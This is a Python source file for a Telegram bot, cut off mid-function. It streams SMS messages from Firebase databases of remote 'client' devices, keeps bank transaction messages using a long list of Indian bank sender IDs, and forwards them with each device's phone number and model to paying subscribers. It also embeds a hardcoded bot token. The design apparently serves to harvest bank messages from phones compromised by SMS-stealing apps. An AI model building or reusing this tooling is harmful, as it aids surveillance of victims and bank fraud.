"""
╔══════════════════════════════════════════════╗
║   ARYAN WATCHER  v5.6 (FINAL · FULL FIXED)   ║
║   Restore Auto-Streams · Chunked All FB      ║
║   Delete by Number · Clear ALL Button        ║
║   Status Loading · Pending = Joined          ║
║   Private Force Join · Flood Control         ║
║   Developed by @Aryan_babu99 (Aryan Babu)    ║
╚══════════════════════════════════════════════╝
pip install aiogram==3.17.0 aiohttp>=3.10.0 uvloop orjson
export BOT_TOKEN=your_token_here
python bot.py
"""

import asyncio, json, os, time, logging, re, html, glob, hashlib
from datetime import datetime
from copy import deepcopy

import aiohttp
from aiohttp import web
from aiogram import Bot, Dispatcher, F, Router
from aiogram.types import (
    Message, CallbackQuery, ReplyKeyboardMarkup, KeyboardButton,
    InlineKeyboardMarkup, InlineKeyboardButton, FSInputFile, MessageOriginChannel,
)
from aiogram.filters import Command
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup
from aiogram.fsm.storage.memory import MemoryStorage
from aiogram.exceptions import TelegramRetryAfter, TelegramAPIError

try:
    import orjson as _json
    _ORJSON = True
except ImportError:
    _json = json
    _ORJSON = False

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s [%(levelname)s] %(message)s",
    datefmt="%H:%M:%S",
)
log = logging.getLogger("AryanWatcher")

# ══════════════════════════════════════════════
#  CONFIG
# ══════════════════════════════════════════════
BOT_TOKEN = os.environ.get("BOT_TOKEN") or "9057840481:AAH2yVxdB3Y_5wOXURwErsxLAuRDSuVDyfU"
OWNER_ID       = 7949539794
ADMIN_ID       = 8897775081
OWNER_USERNAME = "@Aryan_babu99"
OWNER_NAME     = "Aryan Babu"
DEVELOPED_BY   = "@Aryan_babu99"
BOT_NAME       = "Aryan Watcher"
FB_LOG_CH      = -1004379319158
FORCE_CH_ID    = -1003223668976
FORCE_CH_LINK  = "https://t.me/+gPNWedQaeUdkZWU1"   # private invite
DATA_FILE      = "bot_data.json"

DEDUP_WINDOW     = 300
DEVICE_CACHE_TTL = 3600
_BOT_USERNAME = None

# ══════════════════════════════════════════════
#  CUSTOM EMOJI IDs
# ══════════════════════════════════════════════
E_FIRE        = "6235628846855492222"
E_HEART       = "6147617184479711380"
E_HACKER      = "6235572922086331108"
E_BLACK_FLAME = "6235582469798630291"
E_HAND        = "6235717714023814969"
E_CALENDAR    = "6238042150324409739"
E_GREEN_CHECK = "6111493206690499107"
E_RED_BADGE   = "6147565374289220368"
E_CHART       = "6147565374289220368"
E_TV          = "6147617184479711380"
E_DIAMOND     = "6235628846855492222"
E_ROCKET      = "6235572922086331108"
E_CLOCK       = "6111493206690499107"
E_CROSS       = "6235717714023814969"
E_BOLT  = "5456140674028019486"
E_CALL  = "5453965363286925977"
E_GLOBE = "4956560549287560231"
E_PHONE = "6303247789761497187"
E_BANK  = "6302990448206022613"
E_MONEY = "4958926882994127612"

def e(eid, fallback="🔥"):
    return f'<tg-emoji emoji-id="{eid}">{fallback}</tg-emoji>'

def collapse_footer():
    return (
        "<blockquote expandable>"
        f"{e(E_DIAMOND, '💎')} <b>{BOT_NAME}</b>\n"
        f"👑 <b>{OWNER_NAME}</b> · <i>{DEVELOPED_BY}</i>\n"
        "━━━━━━━━━━━━━━━━━━━\n"
        f"{e(E_BOLT, '⚡')} <i>Streaming · Real-Time · Bank Filter</i>\n"
        f"{e(E_ROCKET, '🚀')} <i>Premium Monitoring Service</i>"
        "</blockquote>"
    )

EMOJI_MAP = {
    "⚡": E_BOLT, "⚡️": E_BOLT, "📞": E_CALL, "🌐": E_GLOBE,
    "📱": E_PHONE, "🏦": E_BANK, "💰": E_MONEY,
}

def replace_emojis_body(body_text):
    escaped = html.escape(body_text)
    has_emoji = False
    for em, cid in EMOJI_MAP.items():
        if em in escaped:
            escaped = escaped.replace(em, e(cid, em))
            has_emoji = True
    return escaped, has_emoji

# ══════════════════════════════════════════════
#  DIAGNOSTIC LOG
# ══════════════════════════════════════════════
_diag_log = []
def diag(event: str):
    _diag_log.append(f"{datetime.now().strftime('%H:%M:%S')} {event}")
    if len(_diag_log) > 80: _diag_log.pop(0)

# ══════════════════════════════════════════════
#  RATE-LIMITED SENDER
# ══════════════════════════════════════════════
_send_locks = {}
_send_last  = {}
MIN_SEND_INTERVAL = 1.2

async def throttled_send(bot: Bot, chat_id: int, method: str, *args, **kwargs):
    if chat_id not in _send_locks:
        _send_locks[chat_id] = asyncio.Lock()
    lock = _send_locks[chat_id]
    async with lock:
        last = _send_last.get(chat_id, 0)
        gap = time.time() - last
        if gap < MIN_SEND_INTERVAL:
            await asyncio.sleep(MIN_SEND_INTERVAL - gap)
        for attempt in range(3):
            try:
                result = await getattr(bot, method)(chat_id, *args, **kwargs)
                _send_last[chat_id] = time.time()
                return result
            except TelegramRetryAfter as ex:
                if attempt == 2:
                    log.error(f"[THROTTLE] giving up chat={chat_id}")
                    diag(f"SEND FAIL chat={chat_id} retry exhausted")
                    return None
                wait = ex.retry_after + 1
                log.warning(f"[THROTTLE] flood wait {wait}s chat={chat_id}")
                await asyncio.sleep(wait)
            except Exception as ex:
                if attempt == 2:
                    log.error(f"[SEND FAIL] chat={chat_id}: {ex}")
                    diag(f"SEND FAIL chat={chat_id}: {str(ex)[:40]}")
                    return None
                await asyncio.sleep(0.5)
        return None

# ══════════════════════════════════════════════
#  BANK SENDERS
# ══════════════════════════════════════════════
BANK_SENDERS = {
    "SBIBNK","SBIPSG","SBIINB","SBINNN","SBINOT","SBIOTP","SBICRD","SBIOLA","MYSBIC",
    "SBICGV","GOSBIC","SBICHR","SBIUPI","SBISMS","SBIALR","SBITXN","SBI","SBICARD",
    "PNBSMS","PNBBNK","PNBOTP","PNBUPI","PNBTXN","PNBALR","PUNB","PUNBOTP","PUNBTXN","PUNBUPI",
    "BOBTXN","BOBMSG","BARBSM","BOBOTP","BOBTRE","BOBCRD","BOBFSL","BOBSCF","BOBCRM",
    "BOBBIZ","BOBUPI","BOBCMS","BOBFRM","BOBALR","BOBSMS","BARB","BARBOTP","BARBTXN",
    "CANBNK","CNRBNK","CANOTP","CANUPI","CANTXN","CANALR","CNRB","CNRBOTP","CNRBTXN","CNRBUPI",
    "INDBNK","INDBKS","INDOTP","INDUPI","INDTXN","INDALR",
    "UCOBNK","UCOOTP","UCOUPI","UCOTXN","UCOALR","UTBI","UTBIOTP","UTBITXN",
    "IABORB","IOBSMS","IOBOTP","IOBUPI","IOBTXN","IOBALR","IOBA","IOBAOTP","IOBATXN",
    "ABORBI","BOISML","BOIINT","BOINJG","BOIVKG","BOIJGB","BOIOTP","BOIUPI","BOITXN","BOIALR","BKID","BKIDOTP",
    "UNIONB","UBISMS","UNIONOTP","UNIONUPI","UNIONTXN","UNIONALR","UBIN","UBINOTP","UBINTXN","UBINUPI",
    "CENTBK","CENTOTP","CENTUPI","CENTTXN","CENTALR","CBOL","CBI",
    "IDBIBK","IDBI","IDBIOTP","IDBIUPI","IDBITXN","IDBIALR","IBKL","IBKLOTP","IBKLTXN",
    "PSBSMS","PSBBNK","PSBOTP","PSBUPI","PSBTXN","PSIB","PSIBOTP","PSIBTXN",
    "MAHB","MAHBSMS","MAHBOTP","MAHBUPI","MAHBTXN",
    "HDFCBK","HDFCBN","HDFCOTP","HDFCUPI","HDFCTXN","HDFCALR","HDFCCR","HDFCFS","HDFC","HDFCBKOTP",
    "ICICIB","ICICIBK","ICICIT","ICICIOTP","ICICIUPI","ICICITXN","ICICIALR","ICICICR",
    "AXISBK","AXIS","AXISOTP","AXISUPI","AXISTXN","AXISALR","AXISCR",
    "KOTAKB","KOTAKS","KOTAKOTP","KOTAKUPI","KOTAKTXN","KOTAKALR","KOTAKCR",
    "KKBK","KKBKOTP","KKBKTXN","KKBKUPI",
    "YESBNK","YESBK","YESOTP","YESUPI","YESTXN","YESALR","YESB","YESBOTP","YESBTXN",
    "IDFCFB","IDFCBK","IDFCTS","IDFSIT","IDFCOTP","IDFCUPI","IDFCTXN","IDFCALR","IDFB","IDFBOTP","IDFBTXN",
    "FDRLBN","FEDBK","FEDOTP","FEDUPI","FEDTXN","FEDALR","FDRL","FDRLOTP","FDRLTXN",
    "INDUSB","INDB","INDUSOTP","INDUSUPI","INDUSALR",
    "JANABN","JANAOTP","JANAUPI","JANATXN",
    "RBLBNK","RBLOTP","RBLUPI","RBLTXN","RBL","RATN","RATNOTP",
    "DLXB","DHANLAXMI","DLXBOTP","KVBL","KVBOTP","KVBUPI","KVBTXN","KVB",
    "SIBANK","SIBSMS","SIBOTP","SIBUPI","SIBTXN","SIBL","SIB",
    "KTKBNK","KARB","KTKOTP","KTKUPI","KTKTXN","CIUB","CIUBOTP","CIUBUPI","CIUBTXN","CUB","CUBOTP",
    "CSBK","CSBOTP","CSBUPI","CSBBNK","CSBALR","NTBL","NAINITAL",
    "DBSBNK","DBSOTP","DBSUPI","BANDHN","BANDHAN","BANDOTP","BANDUPI","BANDH",
    "DCBANK","DCBBNK","DCBOTP","DCBUPI","DCBTXN","DCBL","DCBLOTP",
    "CITIBK","CITIOTP","CITIUPI","HSBCIN","HSBCOTP","HSBCUPI","SCBANK","SCBOTP","SCBUPI",
    "DBOTP","DBUPI","BARCLY","BARCLAYS",
    "AUBANK","AUBL","AUOTP","AUUPI","AUTXN","AUBLOTP","AUBLTXN",
    "UJJIVAN","UJJIVN","UJJOTP","UJJUPI","UJJIVNOTP",
    "EQUITAS","EQOTP","EQUPI","EQUTS","EQUTSOTP",
    "SURYODAY","SSFBNK","SRYLTD","SURYAOTP","SURYAUPI","SURYOD","SURYOOTP",
    "UTKARSH","UTKOTP","UTKUPI","UTKS","UTKSOTP",
    "ESAF","ESAFOTP","ESAFUPI","ESAFB","ESAFBOTP",
    "CAPITAL","CAPSFB","CAPOTP","CAPUPI","CAPSFBOTP",
    "FINCARE","FINCAR","FINOTP","FSNBK","FSNBKOTP","FSFB","FSFBANK",
    "PAYTM","PAYTMB","PAYTMOTP","PAYTMUPI","PAYTMNB","PAYTMTXN",
    "AIRBNK","AIRPOTP","AIRUPI","AIRTXN","AIRBNKOTP",
    "JIOBKS","JIOOTP","JIOUPI","JIOTXN","JIOBKSOTP",
    "IPPBNK","IPPBOTP","IPPBUPI","IPPB","IPPBTXN",
    "NSDLPB","NSDLOTP","NSDLTXN","FINOPB","FINO","FINOOTP","FINOTXN","ADITYAPB","APBOTP",
    "ONECRD","SLICEP","LAZPAY","JUPBNK","CREDCP","JUSBNK",
    "BHIMAP","BHIM","BHIMOTP","PHONEPE","PHONEP","PPEOTP",
    "GPAY","GOOGLEPAY","GPAYOTP","AMZPAY","AMAZONPAY","AMZOTP",
    "MOBIKWIK","MOBIK","MOBIOTP","FREECHARGE","FREECH","FCOTP",
    "RAZORPAY","RAZOR","RZPOTP","PAYU","PAYUOTP","CCAVENUE","CCAOTP",
    "BILLDESK","BILLOTP","CASHFREE","CSHFRE","CFOTP",
    "OLAMONEY","OLAOTP","UBERPAY","UBEROTP","SIMPLE","SIMPLEOTP",
    "CRED","CREDOTP","POPCLUB","POPOTP","DREAMPLUG","DREAMOTP","MONEYVIEW","MONEYOTP",
    "BAJAJF","BAJAJ","BAJOTP","BAJFIN","BAJAJFS","BAJFS","BAJALR","BAJAJHFL","BAJHL","BHLOTP",
    "CHOFIN","CHOLA","CHOLOTP","MUTHUT","MUTFIN","MUTHOTP","MUTMOTP","MCSLTD","MCSOTP",
    "HDBFSL","HDBOTP","SATINC","SATIN","SATOTP","CREDLA","CREDILA","CREDOTP",
    "MHOFIN","MANAPPURAM","MANOTP","HEROFI","HEROFC","HEROOTP","MMTRIP","MMTOTP",
    "ABCINV","ABCMONEY","ABCOTP","KOTAKS","KOTSEC","KSOTP",
    "TATACAP","TATCAP","TATOTP","SHRIRAM","SHRIFIN","SHRMOTP","LNTFIN","LNTF","LNTOTP",
    "PNBHFL","PNBH","PNBHOTP","LICHFL","LICHF","LICOTP","HDFCHFL","HDFCH","HDFOTP",
    "ICICIHFL","ICICIH","ICIHOTP","SBINBFC","SBIHFC","SBFOTP",
    "PIRAMAL","PIRM","PIRMOTP","ADITYA","ABCL","ABCLOTP","TATA","TATAC","TATOTP",
    "MAHINDRA","MAHIND","MAHOTP","TRACTOR","TMF","TMFOTP","UGRO","UGROOTP",
    "CAPRIF","CAPRI","CAPROTP","INCRED","INCREDOTP","LENDINGK","LENDOTP",
    "OFBUSINESS","OFB","OFBOTP","INDIASHL","ISHL","ISHLOTP",
    "RELIANCE","RCL","RCLOTP","INDOSTAR","INDOST","INDOTP",
    "PIRAMALH","PIRHFL","PIRHOTP","ADANIF","ADNFOTP","JIOFIN","JIOF","JIOFOTP",
    "SBICRD","SBICGV","SBICHR","SBICARD","HDFCCR","HDFCCRD","ICICICR","ICICICRD",
    "AXISCR","AXISCRD","KOTAKCR","KOTAKCRD","YESCR","YESCRD","IDFCCR","IDFCCRD",
    "AMEX","AMEXOTP","CITICR","SCBCR","RBLCR","FEDCR","BOBCRD","BOBFSL",
    "SRCB","BCBM","TJSB","TJSBNK","TJSBIB","TJSBPM","TJSBSB","COSMOS","COSMOSB","COSB",
    "NKGSBK","NKGSB","MSBLPN","SDCCBK","BCUBHO","SVCB","SVCX","SVSX","KJSB",
    "ABHY","ABHYUDAYA","AMDN","AHMEDNAGAR","AJHC","ALMORA","AUCB","BARB","BGBX","BMSX",
    "BMBL","KDIX","SULX","SUNB","SUMX","SUTB","SSLX","UNSX",
    "BNBX","BNCX","BNSX","BSBX","BKCX","BJUX","BKXS","BKDN",
    "DCB","DCBBNK","DCBANK","NKB","NKBOTP","PATS","PATAN","PATANB","RSCB","RSCBOTP",
    "SMCBLT","SMCBL","SMCBOTP","SDCCOTP","VARA","VARACHHA","VARAOTP","VASB","VASAI","VASAOTP",
    "VSB","VIJAYA","VSBOTP","YAVATMAL","YAV","YAVOTP","ZILA","ZILAOTP",
    "AKOLAOTP","AMR","AMROTP","ANDB","ANDBOTP","APNAB","APNAOTP","BNSOTP","BHANDOTP",
    "BCBMOTP","BJUXOTP","BNBXOTP","CHITOTP","CITZOTP","DEOGOTP","DOMBOTP",
    "GANESHOTP","GOKAKOTP","HPSCB","HPSOTP","IDUKOTP","INDOREOTP","JALGOTP",
    "JKBANK","JKOTP","JANATAOTP","KALYOTP","KANARAOTP","KARADOTP","KERALAOTP",
    "KOLHOTP","KOTAOTP","LATUROTP","MADHOTP","MSBLOTP","MALKOTP","MANDOTP",
    "MANJOTP","MEHSOTP","MOTIOTP","NAGOTP","NAGPOTP","NANDOTP","NASHOTP",
    "NILKOTP","NIRMOTP","NUTANOTP","PANDOTP","PARBOTP","PIMPOTP","PUNEOTP",
    "RAJKOTP","RATNOTP","SANGOTP","SANGLOTP","SATARAOTP","SHIVOTP","SHREEOTP",
    "SOLAOTP","SURATOTP","THANEOTP","TIRUOTP","UDGIOTP","UNAOTP",
    "VARDOTP","VIJAYOTP","VISHOTP","WARDHAOTP",
    "BGBOTP","BGBUPI","BARODAUP","BARUPOTP","KGB","KGBOTP","KGBUPI","JRGB","JRGBOTP",
    "MPGB","MPGBOTP","APGB","APGBOTP","TSGB","TSGBOTP","JHGB","JHGBOTP","UKGB","UKGBOTP",
    "HPGB","HPGBOTP","PBGB","PBGBOTP","HGB","HGBOTP","UPGB","UPGBOTP",
    "BRGB","BRGBOTP","WBGB","WBGBOTP","ORGB","ORGBOTP","ASGB","ASGBOTP",
    "MEGB","MEGBOTP","NAGB","NAGBOTP","MIZGB","MIZGBOTP","TRGB","TRGBOTP",
    "SKGB","SKGBOTP","JKGB","JKGBOTP","CGGB","CGGBOTP","GGB","GGBOTP",
    "JGB","JGBOTP","SGB","SGBOTP","VGB","VGBOTP","DGB","DGBOTP",
    "NPCI","NPCIOTP","NPCIUPI","UPI","UPIOTP","UPITXN","IMPS","IMPSOTP","IMPSTXN",
    "NEFT","NEFTOTP","NEFTTXN","RTGS","RTGSOTP","RTGSTXN","BHARATQR","BHARATBILL",
    "AEPS","AEPSOTP",
}

STRONG_BANK_KW = re.compile(
    r"(?:debited|credited|a/c\s*(?:no\.?|num|xx|x\*|\*+|account)|"
    r"account\s*(?:no\.?|num|xx|\*+)|avail\s*bal|available\s*bal|"
    r"closing\s*bal|total\s*bal|clr\s*bal|txn\s*(?:id|no|ref|date)|"
    r"transaction\s*(?:id|no|ref)|utr\s*(?:no|id)?|rrn\s*(?:no)?|"
    r"ref\s*(?:no|id|num)|neft\s*(?:txn|ref)|imps\s*(?:txn|ref)|"
    r"rtgs\s*(?:txn|ref)|upi\s*(?:txn|ref|id))", re.I)

REJECT_KW = re.compile(
    r"(?:otp|one.?time|verification code|promo|cashback offer|offer|discount|"
    r"login|new login|shipped|delivered|order|bill due|statement|"
    r"congratulations|prize|free|win|claim|challan|e.?challan|vehicle|"
    r"rto|morTH|paynow|traffic|violation|red light|jumping|fined|parivahan|"
    r"vaahan|check status|nxt.?gen|nxtpio|pages\.dev|bit\.ly|tinyurl|"
    r"traffic police|police|gj\d{2}|gj\d{2}[a-z]{2}\d{4})", re.I)

NON_BANK_DLT = {
    "AMZN","AMAZON","FLPKRT","SWIGGY","ZOMATO","UBER","OLA","MYNTRA","AJIO",
    "NYKAA","MEESHO","IRCTC","DMART","BIGBAS","DOMINO","PIZZAH","KFCIN","MCD",
    "VODAFN","AIRTEL","JIOINF","MTNL","BSNL","TATACL","RELIAN","CROMA",
    "GOOGL","GOOGLE","TWITTR","FACEBOOK","INSTA","WHATSAPP","LINKDN","SNAPCHAT","TELEGR",
}

def looks_like_bank_sender(sid):
    if not sid or sid in ("—", "UNKNOWN"): return False
    s = sid.upper().strip()
    if not (3 <= len(s) <= 10): return False
    if not re.match(r'^[A-Z][A-Z0-9]{2,9}$', s): return False
    if s.isdigit(): return False
    if s in NON_BANK_DLT: return False
    return True

def extract_sender_id(frm):
    f = (frm or "").upper().strip()
    if "-" in f:
        parts = f.split("-")
        if len(parts[-1]) == 1 and parts[-1] in ("S", "T", "P", "G"):
            parts = parts[:-1]
        f = parts[-1] if parts else f
    return f.strip()

def extract_sender_full(md, body):
    raw_values = []
    fields = ["originatingAddress","originating_address","senderId","sender_id",
              "senderAddress","sender_address","sender","from","address","source",
              "origin","phoneNumber","phone_number","msisdn","number"]
    for f in fields:
        v = md.get(f)
        if v is None or v == "": continue
        if isinstance(v, dict):
            for inner in ("number","address","id","phone","phoneNumber","value","name"):
                iv = v.get(inner)
                if iv: raw_values.append(str(iv).strip()); break
        elif isinstance(v, list): continue
        else: raw_values.append(str(v).strip())
    sender_id, sender_number = "", ""
    for raw in raw_values:
        if not raw: continue
        raw_clean = raw.strip()
        digits = re.sub(r'\D', '', raw_clean)
        if len(digits) >= 10:
            if not sender_number: sender_number = raw_clean
            continue
        if raw_clean.isdigit() and len(raw_clean) <= 4: continue
        if not sender_id:
            if "-" in raw_clean:
                parts = raw_clean.upper().split("-")
                for p in parts:
                    p = p.strip()
                    if 3 <= len(p) <= 10 and not p.isdigit():
                        sender_id = p; break
                if not sender_id: sender_id = raw_clean.upper()
            else: sender_id = raw_clean.upper()
    if not sender_id:
        m = re.search(r'[-–]\s*([A-Za-z][A-Za-z0-9]{2,10})\s*\.?\s*$', body.strip())
        if m:
            candidate = m.group(1).upper()
            common_words = {"THE","AND","FOR","YOU","ARE","NOT","YOUR","WITH","THIS","FROM"}
            if candidate not in common_words: sender_id = candidate
    return sender_id or "—", sender_number or "—"

def is_bank_sms(sender_id, sender_number, body, d):
    if not body: return False, "empty body"
    m = REJECT_KW.search(body.lower())
    if m: return False, f"reject: {m.group(0)}"
    clean_sid = ""
    if sender_id and sender_id != "—":
        clean_sid = sender_id.upper().strip()
        if "-" in clean_sid:
            parts = clean_sid.split("-")
            if len(parts[-1]) == 1 and parts[-1] in ("S","T","P","G"):
                parts = parts[:-1]
            clean_sid = parts[-1].strip()
    if not clean_sid and sender_number and sender_number != "—":
        cand = extract_sender_id(sender_number)
        if looks_like_bank_sender(cand): clean_sid = cand
    if not clean_sid: return False, "no sender id"
    if clean_sid in BANK_SENDERS:
        return True, f"sender_id: {clean_sid}"
    dynamic = d.get("dynamic_senders", [])
    if clean_sid in dynamic:
        return True, f"learned_sender: {clean_sid}"
    if looks_like_bank_sender(clean_sid) and STRONG_BANK_KW.search(body):
        dynamic.append(clean_sid); d["dynamic_senders"] = dynamic[-500:]
        return True, f"auto_learned: {clean_sid}"
    return False, f"sender {clean_sid} not whitelisted"

# ══════════════════════════════════════════════
#  STORAGE
# ══════════════════════════════════════════════
_DEF = {
    "bot_on": True, "users": {}, "fb_log_seen": [], "banned": [],
    "admins": [OWNER_ID, ADMIN_ID], "dynamic_senders": [],
    "device_cache": {}, "watch_hashes": {}, "global_dedup": {},
    "dead_firebases": [],
}
_DATA = None

def load():
    global _DATA
    if _DATA is None:
        if os.path.exists(DATA_FILE):
            try:
                with open(DATA_FILE) as f: _DATA = json.load(f)
            except Exception as ex:
                log.error(f"load err: {ex}"); _DATA = deepcopy(_DEF)
        else: _DATA = deepcopy(_DEF)
        for k, v in _DEF.items(): _DATA.setdefault(k, deepcopy(v))
        for a in (OWNER_ID, ADMIN_ID):
            if a not in _DATA["admins"]: _DATA["admins"].append(a)
    return _DATA

_saving = False
_pending = False
_save_lock = asyncio.Lock()

def save(d=None):
    global _saving, _pending
    if _saving: _pending = True; return
    _saving = True
    asyncio.create_task(_do_save())

async def _do_save():
    global _saving, _pending
    await asyncio.sleep(0.4)
    async with _save_lock:
        try:
            with open(DATA_FILE, "w") as f: json.dump(_DATA, f, indent=2)
        except Exception as ex: log.error(f"save err: {ex}")
        _saving = False
        if _pending: _pending = False; save()

def usr(uid, d):
    k = str(uid)
    if k not in d["users"]:
        d["users"][k] = {
            "firebases": [], "channels": [], "seen_msgs": {},
            "username": "", "debug": False, "watching": {},
            "stats": {"sent": 0, "rejected": 0, "today": 0, "date": ""},
        }
    u = d["users"][k]
    u.setdefault("firebases", []); u.setdefault("channels", [])
    u.setdefault("seen_msgs", {}); u.setdefault("username", "")
    u.setdefault("debug", False); u.setdefault("watching", {})
    u.setdefault("stats", {"sent": 0, "rejected": 0, "today": 0, "date": ""})
    return u

def is_admin(uid, d):
    return uid in d.get("admins", [])

def prune_caches(d):
    now = time.time()
    cache = d.get("device_cache", {})
    if cache:
        stale = [k for k, v in cache.items() if now - v.get("ts", 0) > 86400]
        for k in stale: cache.pop(k, None)
    dead = d.get("dead_firebases", [])
    if len(dead) > 5000:
        d["dead_firebases"] = dead[-5000:]
    wh = d.get("watch_hashes", {})
    if len(wh) > 1000:
        items = sorted(wh.items(), key=lambda x: x[1].get("ts", 0))
        for k, _ in items[:len(wh)-1000]: wh.pop(k, None)

# ══════════════════════════════════════════════
#  SESSION
# ══════════════════════════════════════════════
_session = None
_error_rate = {}

def get_session():
    global _session
    if _session is None or _session.closed:
        connector = aiohttp.TCPConnector(
            limit=500, limit_per_host=50, ttl_dns_cache=300
        )
        _session = aiohttp.ClientSession(connector=connector)
    return _session

async def report_error(bot, key, msg_text):
    now = time.time()
    if now - _error_rate.get(key, 0) < 300: return
    _error_rate[key] = now
    await throttled_send(bot, OWNER_ID, "send_message",
        f"⚠️ <b>ERROR</b>\n━━━━━━━━━━━━━━━━━━━\n"
        f"🔑 <b>Key</b> : <code>{html.escape(key[:60])}</code>\n"
        f"📝 <b>Msg</b> : <code>{html.escape(msg_text[:300])}</code>\n"
        f"💎 <b>{BOT_NAME}</b> • <i>{DEVELOPED_BY}</i>",
        parse_mode="HTML")

def norm_fb(url):
    if not isinstance(url, str): return ""
    u = url.strip().rstrip("/")
    if not u: return ""
    if not u.startswith("http"): u = "https://" + u
    return u

async def fb_get(session, base, path, timeout=15):
    try:
        async with session.get(f"{base}{path}", timeout=aiohttp.ClientTimeout(total=timeout)) as r:
            if r.status != 200: return {}
            d = await r.json(content_type=None)
            return d if isinstance(d, dict) else {}
    except Exception: return {}

def _dev_online(dd):
    if not isinstance(dd, dict): return False
    if dd.get("status") is True: return True
    if dd.get("isOnline") or dd.get("online"): return True
    if dd.get("status") in ("online", "active"): return True
    return False

async def get_device_info_cached(fb_url, dev_id, d):
    cache = d.get("device_cache", {}).get(dev_id)
    now = time.time()
    if cache and now - cache.get("ts", 0) < DEVICE_CACHE_TTL: return cache
    session = get_session()
    dev = await fb_get(session, fb_url, f"/clients/{dev_id}.json")
    if not dev:
        return {"phone": "—", "model": "—", "online": False, "ts": now}
    phone = "—"
    sims = dev.get("sims", [])
    if isinstance(sims, list) and len(sims) > 0 and isinstance(sims[0], dict):
        phone = sims[0].get("phoneNumber", "—") or "—"
    info = {"phone": phone, "model": dev.get("modelName", "—"),
            "online": _dev_online(dev), "ts": now}
    d.setdefault("device_cache", {})[dev_id] = info
    return info

# ══════════════════════════════════════════════
#  MARK DEAD FIREBASE
# ══════════════════════════════════════════════
async def mark_dead_firebase(bot, fb_url, status):
    d = load()
    dead = d.setdefault("dead_firebases", [])
    if fb_url in dead: return
    dead.append(fb_url); save(d)
    log.warning(f"[SSE] {fb_url} → {status} — marked DEAD")
    diag(f"DEAD {fb_url}: {status}")
    for uid_str, uu in d["users"].items():
        if fb_url in uu.get("firebases", []):
            try:
                await throttled_send(bot, int(uid_str), "send_message",
                    f"⚠️ <b>FIREBASE SUSPENDED</b>\n"
                    "━━━━━━━━━━━━━━━━━━━\n"
                    f"🌐 <code>{fb_url}</code>\n"
                    "━━━━━━━━━━━━━━━━━━━\n"
                    f"❌ <b>Status {status}</b>\n"
                    "• Free tier quota cross (402)\n"
                    "• Billing disabled\n"
                    "• DB suspended/deleted\n\n"
                    "🔧 <b>Fix</b>: Firebase Console → Billing → Enable Blaze\n"
                    "Or use new DB\n\n"
                    "<i>Stream auto-stopped. Error spam band.</i>",
                    parse_mode="HTML")
            except Exception: pass

# ══════════════════════════════════════════════
#  SSE STREAM
# ══════════════════════════════════════════════
_stream_tasks = {}

async def fb_stream_worker(bot, uid, fb_url, session):
    backoff = 5
    while True:
        try:
            url = f"{fb_url}/clients.json"
            headers = {"Accept": "text/event-stream"}
            async with session.get(url, headers=headers,
                timeout=aiohttp.ClientTimeout(total=None, sock_read=None, sock_connect=15)) as resp:
                if resp.status != 200:
                    if resp.status in (401, 402, 403, 404):
                        await mark_dead_firebase(bot, fb_url, resp.status)
                        return
                    await asyncio.sleep(backoff)
                    backoff = min(backoff * 2, 60); continue
                backoff = 5
                log.info(f"[SSE] connected {fb_url} (uid={uid})")
                diag(f"SSE OK {fb_url}")
                buf = ""
                async for raw in resp.content.iter_any():
                    try: text = raw.decode("utf-8", errors="ignore")
                    except Exception: continue
                    buf += text
                    while "\n\n" in buf:
                        chunk, buf = buf.split("\n\n", 1)
                        await handle_sse_chunk(bot, uid, fb_url, chunk)
        except asyncio.CancelledError: return
        except Exception as ex:
            await report_error(bot, f"sse_err:{fb_url}", f"{type(ex).__name__}: {ex}")
            await asyncio.sleep(backoff)
            backoff = min(backoff * 2, 60)

async def handle_sse_chunk(bot, uid, fb_url, chunk):
    data_lines = []
    for line in chunk.splitlines():
        if line.startswith("data:"): data_lines.append(line[5:].strip())
    if not data_lines: return
    raw = "\n".join(data_lines)
    if raw.strip() in ("null", ""): return
    try: payload = _json.loads(raw) if _ORJSON else json.loads(raw)
    except Exception: return
    if not isinstance(payload, dict): return
    path = payload.get("path", "/")
    data = payload.get("data")
    if not data: return
    if "message" in path.lower() or "sms" in path.lower():
        await process_message_event(bot, uid, fb_url, path, data)

# ══════════════════════════════════════════════
#  MESSAGE PROCESSOR
# ══════════════════════════════════════════════
async def process_message_event(bot, uid, fb_url, path, data):
    d = load()
    parts = [p for p in path.split("/") if p]
    dev_id, store = "unknown", "msg"
    if "clients" in parts:
        idx = parts.index("clients")
        if idx + 1 < len(parts): dev_id = parts[idx + 1]
        if idx + 2 < len(parts): store = parts[idx + 2]
    elif parts:
        dev_id = parts[0]
        if len(parts) > 1: store = parts[1]

    msgs = {}
    if isinstance(data, dict):
        single_msg_keys = ("body","message","text","content","smsBody","messageBody",
            "smsContent","from","sender","address","originatingAddress","timestamp")
        if any(k in data for k in single_msg_keys):
            tail = parts[-1] if parts and parts[-1].lower() not in ("messages","sms","clients") else None
            mid = tail or hashlib.md5(f"{data}".encode("utf-8")).hexdigest()[:16]
            msgs[mid] = data
        else: msgs = data

    now_ts = int(time.time())
    changed = False

    for mid, md in msgs.items():
        if not isinstance(md, dict): continue
        body = (md.get("body") or md.get("message") or md.get("text") or
                md.get("content") or md.get("smsBody") or md.get("messageBody") or
                md.get("smsContent") or "")
        if not body or not body.strip(): continue

        ts = md.get("timestamp") or md.get("time") or md.get("date") or md.get("receivedAt") or ""
        fp = hashlib.md5(f"{mid}|{body}".encode("utf-8")).hexdigest()[:16]

        global_key = f"{fb_url}|{dev_id}"
        gseen = d.setdefault("global_dedup", {}).setdefault(global_key, {})
        if fp in gseen and (now_ts - gseen[fp]) < DEDUP_WINDOW:
            diag(f"DEDUP skip {fb_url}")
            continue
        gseen[fp] = now_ts; changed = True
        if len(gseen) > 3000:
            items = sorted(gseen.items(), key=lambda x: x[1] if isinstance(x[1], int) else 0)
            for k, _ in items[:1500]: gseen.pop(k, None)

        sender_id, sender_number = extract_sender_full(md, body)
        is_bank, reason = is_bank_sms(sender_id, sender_number, body, d)
        diag(f"SMS {fb_url[:30]} bank={is_bank} ({reason[:30]})")

        ts_str = "—"
        if ts:
            try:
                t = int(ts)
                if t > 1e12: t //= 1000
                ts_str = datetime.fromtimestamp(t).strftime("%d/%m/%Y %H:%M:%S")
            except Exception: ts_str = str(ts)

        dev_info = await get_device_info_cached(fb_url, dev_id, d)
        safe_body = html.escape(body)
        safe_sid  = html.escape(sender_id or "—")
        safe_snum = html.escape(sender_number or "—")
        safe_dev  = html.escape(dev_id)
        safe_fb   = html.escape(fb_url)
